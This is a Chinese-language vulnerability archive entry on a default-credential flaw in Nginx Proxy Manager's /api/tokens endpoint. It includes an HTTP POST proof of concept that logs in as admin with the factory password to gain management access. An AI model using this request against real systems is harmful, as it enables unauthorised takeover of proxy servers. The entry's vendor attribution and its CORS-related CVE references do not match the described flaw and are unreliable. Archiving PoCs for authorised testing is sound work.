---
title: Nginx Proxy Manager /api/tokens 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: nginx
product: Nginx Proxy Manager
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/VX8xDqnvXCuaAwIsO6WiPsTZTCsUPbwjbHxpked0DYuJqzycJlT-g215Bjo3GH_RQeKZNN6owlYxhaWzsW65exzlN75A8A68am4T_mY
references:
- https://github.com/NginxProxyManager/nginx-proxy-manager/issues/4509
- https://nvd.nist.gov/vuln/detail/CVE-2025-50579
- https://medium.com/@juanfelipeoz.rar/cve-2025-50579-cors-misconfiguration-in-nginx-proxy-manager-v2-12-3-91c2f3d0b020
- https://www.knowsafe.com/ti/info/0/986337
---

# Nginx Proxy Manager /api/tokens 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VX8xDqnvXCuaAwIsO6WiPsTZTCsUPbwjbHxpked0DYuJqzycJlT-g215Bjo3GH_RQeKZNN6owlYxhaWzsW65exzlN75A8A68am4T_mY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：Nginx Proxy Manager
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

Nginx Proxy Manager 是 Nginx 公司推出的一款开源 Nginx 管理平台，专为简化 Nginx 反向代理和负载均衡配置设计。该产品提供可视化的 Web 管理界面，支持创建和管理代理主机、配置 SSL 证书、设置负载均衡策略、监控访问流量、管理用户权限等核心功能。Nginx Proxy Manager 采用 Node.js 和 Vue.js 架构开发，提供 RESTful API，支持多用户权限管理，广泛应用于 Web 服务代理、API 网关管理、微服务架构和 SSL 证书自动化管理等场景。Nginx Proxy Manager 的 /api/tokens 接口存在默认口令漏洞，系统使用了预设的默认管理员凭证（用户名 admin@example.com，密码 changeme），攻击者可直接使用这些凭据登录系统，获取管理权限。

## PoC

```http
POST /api/tokens HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 54
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Safari/605.1.15
Connection: close
Accept-Encoding: gzip

{"identity": "admin@example.com","secret": "changeme"}
```

独立文件：[`pocs/2026/2026_nginx-proxy-manager-api-tokens-默认口令漏洞.http`](../../pocs/2026/2026_nginx-proxy-manager-api-tokens-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/NginxProxyManager/nginx-proxy-manager/issues/4509
- https://nvd.nist.gov/vuln/detail/CVE-2025-50579
- https://medium.com/@juanfelipeoz.rar/cve-2025-50579-cors-misconfiguration-in-nginx-proxy-manager-v2-12-3-91c2f3d0b020
- https://www.knowsafe.com/ti/info/0/986337
